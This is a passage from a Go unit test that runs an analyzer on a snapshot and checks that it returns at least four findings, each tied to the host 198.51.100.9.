	found := AnalyzeSnapshot(snap).Findings
	if len(found) < 4 {
		t.Fatalf("%d findings", len(found))
	}
	for _, f := range found {
		if f.Asset.Host != "198.51.100.9" {
			t.Errorf("%s: host %q", f.RuleID, f.Asset.Host)
		}
	}
}
